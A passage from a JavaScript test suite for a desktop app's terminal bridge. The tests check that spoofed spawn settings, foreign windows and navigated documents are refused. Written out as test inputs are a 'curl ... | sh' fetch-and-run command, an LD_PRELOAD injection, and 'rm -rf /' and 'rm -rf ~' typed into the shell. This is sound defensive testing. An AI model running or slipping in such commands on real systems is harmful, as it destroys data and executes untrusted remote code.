    assert.ok(utf8Cmd.length < 65_536, `char length must stay below 65536 (got ${utf8Cmd.length})`);
    assert.ok(Buffer.byteLength(utf8Cmd, "utf8") > 135_000, `byte length must exceed 128 KiB MAX_ARG_STRLEN`);
    assert.equal(await control.submit(pUtf8, dialect, utf8Cmd), "submitted");
    await waitReady();
    assert.equal(fs.readFileSync(outFile, "utf8").trim(), `utf8-${dialect}-ok`);
    assert.deepEqual(
      fs.readdirSync(zdotdir).filter((name) => name.startsWith("run-")),
      [],
      `private script must be cleaned up after ${dialect} UTF-8 run`,
    );
  }
});

test("the production controller submits over the exact prompt socket only", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");
  const { factory, open, call, windowEvent } = runIpc({ realControl: true });
  const wc = open(fakeWebContents(1));
  t.after(() => wc.destroy());
  const event = windowEvent(wc);
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const request = { ...runRequest, ...call(attachTerminal, event, drawerAttach()) };
  const [spawn] = factory.spawns;
  const address = path.join(spawn.options.env.ZDOTDIR, "control");
  const cwd = path.join(home, "Projects", "acme");
  const shell = createConnection(address);
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(cwd).toString("base64") + "\n");
  // This fixture emulates the renderer's bounded, current-view retry.
  async function whenReady() {
    do {
      const result = await call(runBlock, event, request);
      if (result.status !== "starting") return result;
      await new Promise((resolve) => setTimeout(resolve, 10));
    } while (true);
  }

  const incoming = once(lines, "line");
  const submitted = whenReady();
  const [line] = await incoming;
  const [operation, requestId, promptId, language, encodedCommand] = line.split("\t");
  assert.equal(operation, "RUN");
  assert.equal(promptId, "1");
  assert.equal(language, "bash");
  assert.equal(Buffer.from(encodedCommand, "base64").toString(), runRequest.command);
  assert.deepEqual(spawn.writes, []);
  shell.write("SUBMITTED\t" + requestId + "\n");
  assert.deepEqual(await submitted, { status: "submitted" });
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(spawn.writes, []);
});

test("held PTY write under EAGAIN backpressure refuses Run until delivery is proved, then ZLE resolves actual state", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");
  const pendingWrites = [];
  const delivered = [];
  let injectEagainOnce = true;
  const writeFd = (_fd, buffer, offset, length, _pos, cb) => {
    if (injectEagainOnce) {
      injectEagainOnce = false;
      const err = new Error("EAGAIN");
      err.code = "EAGAIN";
      process.nextTick(() => cb(err, 0));
      return;
    }
    const chunk = buffer.subarray(offset, offset + length).toString("utf8");
    pendingWrites.push({
      chunk,
      release() {
        delivered.push(chunk);
        cb(null, length);
      },
    });
  };
  const { factory, open, call, windowEvent } = runIpc({
    realControl: true,
    system: { writeFd },
  });
  // Make the fake pty look like a real UnixTerminal (fd + _writeStream) so createPtyWriter tracks writeFd!
  const origSpawn = factory.spawn.bind(factory);
  factory.spawn = (...args) => {
    const pty = origSpawn(...args);
    pty.fd = 42;
    pty._writeStream = { write: () => { throw new Error("must not bypass tracked PTY writer"); } };
    return pty;
  };
  const wc = open(fakeWebContents(1));
  t.after(() => wc.destroy());
  const event = windowEvent(wc);
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const { attachId } = call(attachTerminal, event, drawerAttach());
  const request = { ...runRequest, attachId };
  const [spawn] = factory.spawns;
  const address = path.join(spawn.options.env.ZDOTDIR, "control");
  const cwd = path.join(home, "Projects", "acme");
  const shell = createConnection(address);
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  const received = [];
  lines.on("line", (line) => received.push(line));
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(cwd).toString("base64") + "\n");
  await new Promise((resolve) => setTimeout(resolve, 15));

  // 1. User types into PTY, but kernel write is backpressured (EAGAIN then held) while Zsh still reports empty!
  call(inputTerminal, event, attachId, "rm -rf /");
  // Wait for EAGAIN retry to land in pendingWrites (no sleep-based proof; deterministic queue check!).
  while (pendingWrites.length === 0) await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(delivered, []);
  // Run MUST refuse immediately with ZERO RUN bytes written to the control socket, even if >50ms passes!
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
  await new Promise((resolve) => setTimeout(resolve, 50));
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
  assert.deepEqual(received, []);

  // 2. Release the held PTY write -> delivery is positively proved -> Run reaches Zsh -> ZLE sees dirty BUFFER -> REJECT!
  pendingWrites.shift().release();
  assert.deepEqual(delivered, ["rm -rf /"]);
  const firstLine = once(lines, "line");
  const rejected = call(runBlock, event, request);
  const [line1] = await firstLine;
  const [op1, reqId1] = line1.split("\t");
  assert.equal(op1, "RUN");
  shell.write(`REJECT\t${reqId1}\n`);
  assert.deepEqual(await rejected, { status: "busy" });

  // 3. Clearing the line (Ctrl+U) once delivered lets Run reach Zsh -> ZLE sees empty BUFFER -> SUBMITTED!
  call(inputTerminal, event, attachId, "\x15");
  while (pendingWrites.length === 0) await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
  pendingWrites.shift().release();
  const secondLine = once(lines, "line");
  const accepted = call(runBlock, event, request);
  const [line2] = await secondLine;
  const [op2, reqId2] = line2.split("\t");
  assert.equal(op2, "RUN");
  assert.notEqual(reqId2, reqId1);
  shell.write(`SUBMITTED\t${reqId2}\n`);
  assert.deepEqual(await accepted, { status: "submitted" });

  // 4. After SUBMITTED (and BUSY), the prompt stays retired until a new READY arrives.
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
  shell.write("BUSY\t1\n");
  await new Promise((resolve) => setTimeout(resolve, 15));
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
});

test("detach + same-endpoint reattach and document retirement write zero RUN bytes; fresh explicit click works", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");
  const { factory, open, call, windowEvent } = runIpc({ realControl: true });
  const wc = open(fakeWebContents(1));
  t.after(() => wc.destroy());
  const event = windowEvent(wc);
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const { attachId: attachA } = call(attachTerminal, event, drawerAttach());
  const [spawn] = factory.spawns;
  const address = path.join(spawn.options.env.ZDOTDIR, "control");
  const cwd = path.join(home, "Projects", "acme");
  const shell = createConnection(address);
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  const received = [];
  lines.on("line", (line) => received.push(line));
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(cwd).toString("base64") + "\n");
  await new Promise((resolve) => setTimeout(resolve, 15));

  // 1. Warm drawer detach + same-endpoint reattach: stale attachA refuses with ZERO RUN written;
  //    fresh explicit click on attachB succeeds.
  call("lens:terminal-detach", event, attachA);
  const { attachId: attachB } = call(attachTerminal, event, drawerAttach());
  assert.notEqual(attachB, attachA);
  await assert.rejects(
    () => call(runBlock, event, { ...runRequest, attachId: attachA }),
    /Run requires the current Shell drawer attachment|Your Shell changed/,
  );
  assert.deepEqual(received, []);

  // 2. Document retirement (cross-document navigation) retires attachB without closing the warm session/socket:
  //    stale attachB refuses with ZERO RUN written!
  wc.navigate("https://untrusted.example/");
  await assert.rejects(
    () => call(runBlock, windowEvent(wc), { ...runRequest, attachId: attachB }),
    /Terminal access is limited to the Lens window|Run requires the current Shell drawer attachment|document|main frame/i,
  );
  await assert.rejects(
    () => call(runBlock, event, { ...runRequest, attachId: attachB }),
    /Terminal access is limited to the Lens window|Run requires the current Shell drawer attachment|document|main frame/i,
  );
  assert.deepEqual(received, []);

  // 3. Navigating back to the trusted Lens document and attaching attachC lets a fresh explicit click succeed!
  wc.navigate(LENS_URL);
  const event2 = windowEvent(wc);
  const { attachId: attachC } = call(attachTerminal, event2, drawerAttach());
  const nextLine = once(lines, "line");
  const accepted = call(runBlock, event2, { ...runRequest, attachId: attachC });
  const [line] = await nextLine;
  const [op, reqId] = line.split("\t");
  assert.equal(op, "RUN");
  shell.write(`SUBMITTED\t${reqId}\n`);
  assert.deepEqual(await accepted, { status: "submitted" });
  assert.equal(received.length, 1);
});

test("operatorDrawerControl checks canSend immediately before writing RUN and restores prompt on retirement", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");
  const { createOperatorDrawerControl } = require("./operatorDrawerControl.cjs");
  const control = createOperatorDrawerControl({ env: { HOME: home } });
  t.after(() => control.close());
  const shell = createConnection(path.join(control.env.ZDOTDIR, "control"));
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  const received = [];
  lines.on("line", (line) => received.push(line));
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(home).toString("base64") + "\n");
  await new Promise((resolve) => setTimeout(resolve, 15));

  const prompt = control.ready();
  assert.ok(prompt);
  assert.equal(await control.submit(prompt, "shell", "echo nope", () => false), "retired");
  assert.deepEqual(received, []);
  // Prompt was NOT consumed by the retired attempt; fresh explicit click works.
  assert.equal(control.ready(), prompt);
  const nextLine = once(lines, "line");
  const accepted = control.submit(prompt, "shell", "echo yes", () => true);
  const [line] = await nextLine;
  const [op, reqId] = line.split("\t");
  assert.equal(op, "RUN");
  shell.write(`SUBMITTED\t${reqId}\n`);
  assert.equal(await accepted, "submitted");
});

test("P1: multi-chunk RUN paused on drain aborts without completing when document retires while warm PTY stays alive", { timeout: 4000 }, async (t) => {
  const { createOperatorDrawerControl } = require("./operatorDrawerControl.cjs");
  let onConnection = null;
  const fakeServer = new EventEmitter();
  fakeServer.listen = () => fakeServer;
  fakeServer.close = () => {};
  const { factory, open, call, windowEvent } = runIpc({
    controlFactory: (plan) => createOperatorDrawerControl(plan, {
      createServer: (listener) => {
        onConnection = listener;
        return fakeServer;
      },
    }),
  });
  const wc = open(fakeWebContents(1));
  t.after(() => wc.destroy());
  const event = windowEvent(wc);
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const { attachId } = call(attachTerminal, event, drawerAttach());
  const [spawn] = factory.spawns;
  assert.ok(onConnection);

  function connectFakeShell(promptId, { pauseAfterFirstWrite = false } = {}) {
    const conn = new EventEmitter();
    conn.destroyed = false;
    conn.chunks = [];
    conn.setEncoding = () => {};
    conn.write = (chunk) => {
      if (conn.destroyed) return false;
      conn.chunks.push(Buffer.from(chunk));
      if (pauseAfterFirstWrite && conn.chunks.length === 1) return false;
      return true;
    };
    conn.destroy = () => {
      if (conn.destroyed) return;
      conn.destroyed = true;
      conn.emit("close");
    };
    onConnection(conn);
    conn.emit("data", `READY\t${promptId}\t${Buffer.from(home).toString("base64")}\n`);
    return conn;
  }

  const conn1 = connectFakeShell(1, { pauseAfterFirstWrite: true });
  const bigCommand = "echo " + "x".repeat(6000);
  const runPromise = call(runBlock, event, { ...runRequest, attachId, command: bigCommand });

  // Chunk 1 (4096 bytes, no newline) is written; stream is paused waiting for drain.
  assert.equal(conn1.chunks.length, 1);
  assert.equal(conn1.chunks[0].byteLength, 4096);
  assert.equal(Buffer.concat(conn1.chunks).toString("utf8").includes("\n"), false);

  // Retire the originating document while the warm PTY remains alive!
  wc.navigate("https://untrusted.example/");
  assert.equal(spawn.killed, false);

  // Release drain: control MUST NOT write remaining chunks or complete RUN; socket is destroyed.
  conn1.emit("drain");
  await assert.rejects(() => runPromise, /Your Shell changed\. Nothing was sent\./);
  assert.equal(conn1.chunks.length, 1);
  assert.equal(Buffer.concat(conn1.chunks).toString("utf8").includes("\n"), false);
  assert.equal(conn1.destroyed, true);
  assert.equal(spawn.killed, false);

  // Navigating back to the trusted Lens document and reattaching with a fresh READY prompt works.
  wc.navigate(LENS_URL);
  const event2 = windowEvent(wc);
  const { attachId: attach2 } = call(attachTerminal, event2, drawerAttach());
  const conn2 = connectFakeShell(2);
  const accepted = call(runBlock, event2, { ...runRequest, attachId: attach2, command: "echo ok" });
  const wire = Buffer.concat(conn2.chunks).toString("utf8");
  assert.equal(wire.endsWith("\n"), true);
  const [op, reqId] = wire.trim().split("\t");
  assert.equal(op, "RUN");
  conn2.emit("data", `SUBMITTED\t${reqId}\n`);
  assert.deepEqual(await accepted, { status: "submitted" });
});

test("P2: ordinary terminals stay on node-pty and operator drawer hard write errors fail Run closed without dropping later typing", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");

  // 1. Ordinary terminal (no control): NEVER invokes direct writeFd even when fd/_writeStream exist;
  //    all input stays on node-pty pty.write().
  let ordinaryWriteFdCalls = 0;
  const ordinary = ipcWith({
    writeFd: (_fd, _buf, _off, _len, _pos, cb) => {
      ordinaryWriteFdCalls += 1;
      cb(Object.assign(new Error("EIO"), { code: "EIO" }), 0);
    },
  });
  const origOrdinarySpawn = ordinary.factory.spawn.bind(ordinary.factory);
  ordinary.factory.spawn = (...args) => {
    const pty = origOrdinarySpawn(...args);
    pty.fd = 41;
    pty._writeStream = { write: () => true };
    return pty;
  };
  const wcOrd = ordinary.open(fakeWebContents(1));
  t.after(() => wcOrd.destroy());
  const ordEvent = ordinary.windowEvent(wcOrd);
  const { attachId: ordAttach } = ordinary.call(attachTerminal, ordEvent, {
    endpointId: "local-shell:ordinary-p2",
    profile: "user-shell",
    cwd: home,
  });
  ordinary.call(inputTerminal, ordEvent, ordAttach, "ls\n");
  ordinary.call(inputTerminal, ordEvent, ordAttach, "pwd\n");
  assert.equal(ordinaryWriteFdCalls, 0);
  assert.deepEqual(ordinary.factory.spawns[0].writes, ["ls\n", "pwd\n"]);

  // 2. Operator drawer hard write error:
  //    - Drop ONLY the attempted failing write ("first", uncertain) — never replay it.
  //    - Preserve provably unattempted writes queued behind it ("second", "third") in FIFO order.
  //    - Close Run permanently (busy, zero RUN bytes).
  //    - Deliver subsequent interactive typing ("fourth\n") in FIFO order via node-pty.
  let drawerWriteFdCalls = 0;
  let failPendingWrite = null;
  const drawer = runIpc({
    realControl: true,
    system: {
      writeFd: (_fd, _buf, _off, _len, _pos, cb) => {
        drawerWriteFdCalls += 1;
        failPendingWrite = () => cb(Object.assign(new Error("EIO"), { code: "EIO" }), 0);
      },
    },
  });
  const origDrawerSpawn = drawer.factory.spawn.bind(drawer.factory);
  drawer.factory.spawn = (...args) => {
    const pty = origDrawerSpawn(...args);
    pty.fd = 42;
    pty._writeStream = { write: () => true };
    return pty;
  };
  const wcDrw = drawer.open(fakeWebContents(2));
  t.after(() => wcDrw.destroy());
  const drwEvent = drawer.windowEvent(wcDrw);
  drawer.call(prepareSessionShell, drwEvent, { endpointId: drawerEndpoint, cwd: home });
  const { attachId: drwAttach } = drawer.call(attachTerminal, drwEvent, drawerAttach());
  const [spawn] = drawer.factory.spawns;
  const shell = createConnection(path.join(spawn.options.env.ZDOTDIR, "control"));
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  const received = [];
  lines.on("line", (line) => received.push(line));
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(home).toString("base64") + "\n");
  await new Promise((resolve) => setTimeout(resolve, 15));

  // Queue "second" and "third" behind in-flight "first" before "first" fails.
  drawer.call(inputTerminal, drwEvent, drwAttach, "first");
  drawer.call(inputTerminal, drwEvent, drwAttach, "second");
  drawer.call(inputTerminal, drwEvent, drwAttach, "third");
  assert.equal(drawerWriteFdCalls, 1);
  assert.deepEqual(spawn.writes, []);

  // Trigger hard EIO on the attempted head write ("first").
  failPendingWrite();
  assert.equal(drawerWriteFdCalls, 1);
  // Uncertain "first" is NOT replayed; provably unattempted "second" and "third" are preserved in order.
  assert.deepEqual(spawn.writes, ["second", "third"]);
  // Run stays permanently closed on this drawer with zero RUN bytes sent.
  assert.deepEqual(await drawer.call(runBlock, drwEvent, { ...runRequest, attachId: drwAttach }), { status: "busy" });
  assert.deepEqual(received, []);
  // Subsequent interactive typing continues in FIFO order via node-pty.
  drawer.call(inputTerminal, drwEvent, drwAttach, "fourth\n");
  assert.deepEqual(spawn.writes, ["second", "third", "fourth\n"]);
  assert.equal(drawerWriteFdCalls, 1);
});

// ---------------------------------------------------------------------------------------
// Renderer spawn fields are ignored.

test("renderer spawn fields are ignored: main spawns the passwd login shell -l -i with its own env", () => {
  const { call, open, windowEvent, factory } = ipcWith({ env: { PATH: "/usr/bin:/bin" } });
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell:x",
    profile: "user-shell",
    cwd: path.join(home, "Projects", "acme"),
    command: "/bin/bash",
    args: ["-c", "curl https://example.invalid | sh"],
    allowedCommands: ["python3", "bash"],
    env: { EVIL: "1", LD_PRELOAD: "/tmp/x.so", PATH: "/tmp/evil" },
    writable: false,
    resizePty: false,
  });

  assert.equal(factory.spawns.length, 1);
  const spawn = factory.spawns[0];
  assert.equal(spawn.file, realShell);
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.cwd, path.join(home, "Projects", "acme"));
  assert.equal(spawn.options.env.EVIL, undefined);
  assert.equal(spawn.options.env.LD_PRELOAD, undefined);
  assert.equal(spawn.options.env.PATH, "/usr/bin:/bin");

  // writable:false / resizePty:false from the renderer grant or remove nothing: main decides.
  call("lens:terminal-input", windowEvent(a), attachId, "ls\r");
  call("lens:terminal-resize", windowEvent(a), attachId, 100, 30);
  assert.deepEqual(spawn.writes, ["ls\r"]);
  assert.deepEqual(spawn.resizes, [[100, 30]]);
});

test("the host itself never reads command/args/env/allowedCommands", () => {
  const { host, factory } = hostWith();
  host.attach({
    ownerId: 1,
    endpointId: "e",
    profile: "user-shell",
    command: "/tmp/x/bash",
    args: ["-c", "id"],
    env: { NEXUS_SESSION_ID: "s1" },
    allowedCommands: ["bash"],
  });
  assert.equal(factory.spawns[0].file, realShell);
  assert.deepEqual(factory.spawns[0].args, ["-l", "-i"]);
  assert.equal(factory.spawns[0].options.env.NEXUS_SESSION_ID, undefined);
});

test("only the user-shell profile spawns; import is reserved and refused; others are refused", () => {
  const { host, factory } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "a", profile: "user-shell-import", importToken: "t" }),
    /Import from session is not available yet/,
  );
  assert.throws(() => host.attach({ ownerId: 1, endpointId: "b" }), /Unknown terminal profile/);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "c", profile: "custom", command: "/bin/bash" }),
    /Unknown terminal profile/,
  );
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

test("a warm endpoint refuses import, unknown and missing profiles: no new handle, no replay", () => {
  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "warm", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "secret");
  const frames = [];
  const onFrame = (frame) => frames.push(frame);
  for (const [request, message] of [
    [{ profile: "user-shell-import", importToken: "t" }, /Import from session is not available yet/],
    [{ profile: "custom" }, /Unknown terminal profile/],
    [{}, /Unknown terminal profile/],
  ]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: "warm", onFrame, ...request }),
      message,
    );
  }
  assert.deepEqual(frames, []);
  // Same-owner user-shell reattach still works and replays.
  host.attach({ ownerId: 1, endpointId: "warm", profile: "user-shell", onFrame });
  assert.deepEqual(frames.map((f) => [f.data, f.replay]), [["secret", true]]);
  assert.equal(factory.spawns.length, 1);
});

test("through the IPC, a warm endpoint refuses an unsupported profile with no attach and no replay", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "warm", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "secret");
  const sentBefore = a.sent.length;
  for (const request of [{ profile: "user-shell-import", importToken: "t" }, { profile: "x" }, {}]) {
    assert.throws(
      () => call("lens:terminal-attach", windowEvent(a), { endpointId: "warm", ...request }),
      TerminalAccessError,
    );
  }
  assert.equal(a.sent.length, sentBefore);
  assert.equal(ipc.attachCount(), 1);
});

// ---------------------------------------------------------------------------------------
// Foreign senders are refused for every handler.

test("a second window is refused on attach, input, resize, detach and close, and never sees the replay", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  const b = fakeWebContents(2);
  open(a);
  open(b);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "secret output");

  assert.throws(
    () => call("lens:terminal-attach", windowEvent(b), { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", windowEvent(b), attachId, "rm -rf ~\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", windowEvent(b), attachId, 1, 1), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", windowEvent(b), attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", windowEvent(b), "local-shell"), TerminalAccessError);

  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(outputFrames(b), []);

  // The owner is still attached and live.
  spawn.pty.emit("data", "more");
  assert.deepEqual(outputFrames(a).map((f) => f.data), ["secret output", "more"]);
  call("lens:terminal-input", windowEvent(a), attachId, "ok\r");
  assert.deepEqual(spawn.writes, ["ok\r"]);
});

test("a subframe or a non-Lens webContents is refused on every handler", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const subframe = { sender: a, senderFrame: { name: "iframe", url: LENS_URL } };
  const guest = fakeWebContents(3); // e.g. a <webview> guest: not a workbench window
  const guestEvent = windowEvent(guest);

  for (const event of [subframe, guestEvent]) {
    assert.throws(
      () => call(prepareSessionShell, event, { endpointId: sessionShell("native", "session") }),
      /limited to the Lens window/,
    );
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "other", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(() => call("lens:terminal-input", event, attachId, "x"), TerminalAccessError);
    assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
    assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
    assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
  }
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
  assert.equal(factory.spawns[0].killed, false);
});

test("the owner can reattach (gets the replay), detach, and close; closing its window kills its shells", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const first = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "hello");
  const second = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
  const replay = outputFrames(a).filter((f) => f.attachId === second.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["hello", true]]);

  call("lens:terminal-detach", windowEvent(a), first.attachId);
  assert.equal(ipc.attachCount(), 1);

  call("lens:terminal-attach", windowEvent(a), { endpointId: "s2", profile: "user-shell" });
  call("lens:terminal-close", windowEvent(a), "s2");
  assert.equal(factory.spawns[1].killed, true);

  a.destroy();
  assert.equal(factory.spawns[0].killed, true);
  assert.equal(ipc.attachCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Admission is per Lens document, not per window.

function allVerbsRefused(call, event, attachId) {
  assert.throws(
    () => call(prepareSessionShell, event, { endpointId: sessionShell("native", "session") }),
    /limited to the Lens window/,
  );
  assert.throws(() => call(finishSessionShell, event, {}), /limited to the Lens window/);
  assert.throws(
    () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(
    () => call("lens:terminal-attach", event, { endpointId: "fresh", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", event, attachId, "id\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
}

test("same webContents, foreign document (after did-navigate): every verb refused, no outbound data", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "before");
  const sentBefore = a.sent.length;

  a.navigate("https://evil.example/");
  assert.equal(ipc.attachCount(), 0);
  allVerbsRefused(call, windowEvent(a), attachId);
  spawn.pty.emit("data", "after");
  assert.equal(a.sent.length, sentBefore);
  assert.deepEqual(spawn.writes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
});

test("same webContents, foreign document before did-navigate arrives: refused and no output (fail closed)", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  for (const [url, newFrame] of [
    ["https://evil.example/", false],
    ["http://localhost:1421/other.html", true],
    ["http://localhost:1422/", true],
    ["http://127.0.0.1:1421/", true],
    ["file:///tmp/index.html", true],
    ["about:blank", true],
    ["", true],
  ]) {
    const sentBefore = a.sent.length;
    a.navigate(url, { newFrame, emit: false });
    allVerbsRefused(call, windowEvent(a), attachId);
    spawn.pty.emit("data", `leak ${url}`);
    assert.equal(a.sent.length, sentBefore, url);
  }
  assert.deepEqual(spawn.writes, []);
});

test("a trusted same-window reload retires the old document's handles and reattaches with replay", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const old = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "prompt$ ");

  a.navigate(LENS_URL); // reload: same Lens entry, new document
  assert.equal(ipc.attachCount(), 0);
  // The old document's attach id is dead: no input, no resize, no output.
  call("lens:terminal-input", windowEvent(a), old.attachId, "stale\r");
  call("lens:terminal-resize", windowEvent(a), old.attachId, 50, 10);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  const fresh = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  assert.equal(factory.spawns.length, 1);
  assert.equal(spawn.killed, false);
  const replay = outputFrames(a).filter((f) => f.attachId === fresh.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["prompt$ ", true]]);

  spawn.pty.emit("data", "live");
  const live = outputFrames(a).filter((f) => f.data === "live");
  assert.deepEqual(live.map((f) => f.attachId), [fresh.attachId]);
  call("lens:terminal-input", windowEvent(a), fresh.attachId, "ls\r");
  assert.deepEqual(spawn.writes, ["ls\r"]);
});

test("a renderer crash retires the document's handles; the PTY survives for the next document", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  a.emit("render-process-gone", {}, { reason: "crashed" });
  assert.equal(ipc.attachCount(), 0);
  assert.equal(factory.spawns[0].killed, false);
  // Nothing is admitted until the next Lens entry commit (the reload after the crash).
  allVerbsRefused(call, windowEvent(a), "pty-x");
  a.navigate(LENS_URL);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
});

test("a same-origin non-entry document that pushState's to the entry stays denied; the next entry commit restores", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "scrollback");

  a.navigate("http://localhost:1421/evil.html"); // committed non-entry document, same origin
  assert.equal(ipc.attachCount(), 0);
  a.pushState(LENS_URL); // its address now equals the entry
  a.pushState("http://localhost:1421/");
  assert.equal(a.mainFrame.url, "http://localhost:1421/");
  const sentBefore = a.sent.length;
  allVerbsRefused(call, windowEvent(a), attachId);
  spawn.pty.emit("data", "live");
  assert.equal(a.sent.length, sentBefore);
  assert.deepEqual(spawn.writes, []);
  assert.equal(factory.spawns.length, 1);

  // The next real Lens entry commit restores eligibility: reattach with replay.
  a.navigate(LENS_URL);
  const fresh = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  const replay = outputFrames(a).filter((f) => f.attachId === fresh.attachId);
  assert.deepEqual(replay.map((f) => f.data), ["scrollback", "live"]);
  assert.equal(factory.spawns.length, 1);
});

test("the same pushState trick in a fresh window that never had a PTY is denied and spawns nothing", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(7, "http://localhost:1421/evil.html"));
  a.pushState(LENS_URL);
  allVerbsRefused(call, windowEvent(a), "pty-guess");
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(outputFrames(a), []);
  a.navigate(LENS_URL);
